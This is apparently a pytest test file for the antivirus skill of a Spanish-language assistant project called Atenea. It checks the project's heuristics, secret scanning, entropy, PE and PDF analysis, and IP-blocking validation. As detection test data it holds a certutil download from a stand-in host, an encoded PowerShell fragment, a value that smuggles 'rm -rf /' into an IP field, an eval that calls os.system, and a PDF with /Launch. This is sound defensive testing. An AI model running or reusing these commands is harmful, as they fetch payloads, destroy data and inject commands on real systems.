import tempfile
from pathlib import Path
import pytest
from pydantic import ValidationError

from brain.rules import CerebroReglas
from core.schemas import ParamSeguridadAntivirus, validar
from skills.antivirus import (
    analizar_binario_pe,
    analizar_documento_ofimatica,
    analizar_heuristicas,
    analizar_script_python,
    calcular_entropia_shannon,
    calcular_sha256,
    defensa_activa,
    ejecutar_analisis_profundo_atenea,
    escanear_archivo,
    escanear_secretos,
    escanear_seguridad,
)


def test_schema_escanear_seguridad():
    param = validar(
        "escanear_seguridad",
        {"accion": "escanear_archivo", "objetivo": "C:\\test\\app.exe"},
    )
    assert isinstance(param, ParamSeguridadAntivirus)
    assert param.accion == "escanear_archivo"
    assert param.objetivo == "C:\\test\\app.exe"

    # Rechazo de campos extra (AT-06)
    with pytest.raises(ValidationError):
        validar("escanear_seguridad", {"accion": "escanear_archivo", "campo_fantasma": 123})


def test_analizar_heuristicas_detecta_ofuscacion(tmp_path: Path):
    script_sospechoso = tmp_path / "malware.ps1"
    script_sospechoso.write_text(
        "powershell.exe -enc JABzACAAPQAgAE4AZQB3AC0ATwBiAGoAZQBjAHQA...",
        encoding="utf-8",
    )
    amenazas = analizar_heuristicas(script_sospechoso)
    assert len(amenazas) > 0
    assert any("PowerShell Base64 Ofuscado" in a for a in amenazas)


def test_analizar_heuristicas_detecta_descargador(tmp_path: Path):
    script_bat = tmp_path / "descarga.bat"
    script_bat.write_text("certutil.exe -urlcache -split -f http://bad.com/p.exe payload.exe", encoding="utf-8")
    amenazas = analizar_heuristicas(script_bat)
    assert len(amenazas) > 0
    assert any("Descargador web sospechoso" in a for a in amenazas)


def test_analizar_heuristicas_archivo_limpio(tmp_path: Path):
    script_limpio = tmp_path / "saludo.py"
    script_limpio.write_text("print('Hola Israel, todo en orden.')\n", encoding="utf-8")
    amenazas = analizar_heuristicas(script_limpio)
    assert len(amenazas) == 0


def test_escanear_secretos_detecta_claves(tmp_path: Path):
    archivo_config = tmp_path / "config.py"
    archivo_config.write_text(
        'OPENAI_API_KEY = "sk-proj-1234567890abcdef1234567890abcdef12345678"\n'
        'AWS_KEY = "AKIAIOSFODNN7EXAMPLE"\n',
        encoding="utf-8",
    )
    resultado = escanear_secretos(str(archivo_config))
    assert resultado["exito"] is True
    assert resultado["total_secretos_encontrados"] >= 2
    tipos = [h["tipo"] for h in resultado["hallazgos"]]
    assert "OpenAI API Key" in tipos
    assert "AWS Access Key" in tipos


def test_calcular_sha256(tmp_path: Path):
    archivo = tmp_path / "datos.txt"
    archivo.write_text("prueba de integridad", encoding="utf-8")
    h = calcular_sha256(archivo)
    assert len(h) == 64
    assert h != "error"


def test_defensa_activa_rechaza_ip_invalida():
    resultado = defensa_activa("bloquear_ip", "999.999.999.999; rm -rf /")
    assert resultado["exito"] is False
    assert "no válida" in resultado["error"]


def test_defensa_activa_rechaza_ataque_ofensivo():
    resultado = defensa_activa("explotar_remoto", "192.168.1.1")
    assert resultado["exito"] is False
    assert "no soportada" in resultado["error"]


def test_rules_interpreta_comandos_seguridad():
    cerebro = CerebroReglas()

    # Escaneo de archivo
    p1 = cerebro.interpretar("Atenea escanea este archivo 'C:\\malware\\test.exe' en busca de algun virus")
    assert p1.accion == "escanear_seguridad"
    assert p1.parametros["accion"] == "escanear_archivo"
    assert "test.exe" in p1.parametros["objetivo"]

    # Inspección de conexiones
    p2 = cerebro.interpretar("revisa conexiones sospechosas")
    assert p2.accion == "escanear_seguridad"
    assert p2.parametros["accion"] == "inspeccionar_sistema"

    # Detección de secretos
    p3 = cerebro.interpretar("busca secretos en C:\\Users\\ifgom\\Desktop\\Atenea")
    assert p3.accion == "escanear_seguridad"
    assert p3.parametros["accion"] == "escanear_secretos"

    # Auditoría de dependencias
    p4 = cerebro.interpretar("audita las dependencias")
    assert p4.accion == "escanear_seguridad"
    assert p4.parametros["accion"] == "auditar_dependencias"

    # Bloqueo defensivo de IP
    p5 = cerebro.interpretar("bloquea la ip 192.168.1.55")
    assert p5.accion == "escanear_seguridad"
    assert p5.parametros["accion"] == "defensa_activa"
    assert p5.parametros["tipo_defensa"] == "bloquear_ip"
    assert p5.parametros["objetivo"] == "192.168.1.55"


def test_skill_escanear_seguridad_dispatch(tmp_path: Path):
    archivo_limpio = tmp_path / "doc.txt"
    archivo_limpio.write_text("contenido seguro", encoding="utf-8")

    param = ParamSeguridadAntivirus(accion="escanear_archivo", objetivo=str(archivo_limpio))
    salida = escanear_seguridad(param, None)
    assert "limpio" in salida.lower() or "no se detectaron amenazas" in salida.lower()
    assert "entropía" in salida.lower()


def test_calcular_entropia_shannon():
    # Datos repetidos -> entropía 0.0
    repetidos = b"A" * 1000
    assert calcular_entropia_shannon(repetidos) == 0.0

    # Todos los bytes uniformemente -> entropía máxima 8.0
    uniformes = bytes(range(256)) * 4
    assert calcular_entropia_shannon(uniformes) == 8.0


def test_analizar_script_python_detecta_ast_peligroso(tmp_path: Path):
    script = tmp_path / "inyeccion.py"
    script.write_text(
        "import os\n"
        "import ctypes\n"
        "eval('__import__(\"os\").system(\"calc\")')\n",
        encoding="utf-8",
    )
    res = analizar_script_python(script)
    assert res["analizado"] is True
    assert "ctypes" in res["modulos_riesgo"]
    assert any("eval()" in l for l in res["llamadas_peligrosas"])


def test_analizar_documento_pdf_sospechoso(tmp_path: Path):
    pdf_malicioso = tmp_path / "factura.pdf"
    pdf_malicioso.write_bytes(b"%PDF-1.4 /JavaScript << /JS (app.alert('malware');) >> /Launch /Action")
    res = analizar_documento_ofimatica(pdf_malicioso)
    assert res["es_documento"] is True
    assert any("/JavaScript" in a for a in res["alertas_documento"])
    assert any("/Launch" in a for a in res["alertas_documento"])


def test_analisis_profundo_atenea_pe_sintetico(tmp_path: Path):
    pe_file = tmp_path / "sample.exe"
    # Construcción de cabecera DOS básica (MZ + offset PE en 0x3C = 64)
    dos_header = bytearray(64)
    dos_header[0:2] = b"MZ"
    dos_header[0x3C:0x40] = (64).to_bytes(4, "little")

    # Cabecera PE (PE\0\0 + File Header: machine=0x8664 x64, 1 sección)
    pe_sig = b"PE\x00\x00"
    file_header = bytearray(20)
    file_header[0:2] = (0x8664).to_bytes(2, "little")  # x64
    file_header[2:4] = (1).to_bytes(2, "little")       # 1 section
    file_header[16:18] = (224).to_bytes(2, "little")   # size of opt header

    opt_header = bytearray(224)
    opt_header[0:2] = (0x20B).to_bytes(2, "little")    # PE32+

    # Sección UPX0 con permisos W+X (0x20000000 | 0x80000000 = 0xA0000020)
    sec_header = bytearray(40)
    sec_header[0:4] = b"UPX0"
    sec_header[8:12] = (512).to_bytes(4, "little")     # VirtualSize
    sec_header[12:16] = (4096).to_bytes(4, "little")   # VirtualAddress
    sec_header[16:20] = (256).to_bytes(4, "little")    # SizeOfRawData
    sec_header[20:24] = (360).to_bytes(4, "little")    # PointerToRawData
    sec_header[36:40] = (0xA0000020).to_bytes(4, "little") # EXECUTE | WRITE

    # Contenido de la sección con llamadas a APIs maliciosas
    sec_payload = b"Payload con VirtualAllocEx y CryptUnprotectData para robar datos." + (b"\x90" * 150)

    binario_completo = bytes(dos_header + pe_sig + file_header + opt_header + sec_header) + sec_payload
    pe_file.write_bytes(binario_completo)

    analisis = analizar_binario_pe(pe_file)
    assert analisis["es_pe"] is True
    assert analisis["arquitectura"] == "x64"
    assert "UPX0" in analisis["secciones_con_permiso_wx"]
    assert "Inyección de Procesos / Memoria" in analisis["apis_sospechosas"]
    assert "Robo de Credenciales / Infostealer" in analisis["apis_sospechosas"]

    # Ejecutar análisis profundo completo
    reporte = ejecutar_analisis_profundo_atenea(pe_file)
    assert reporte["score_amenaza"] >= 65
    assert "CRÍTICO" in reporte["nivel_riesgo"] or "SOSPECHOSO" in reporte["nivel_riesgo"]
    assert "ATENEA" in reporte["veredicto_atenea"]
    assert "sample.exe" in reporte["veredicto_atenea"]

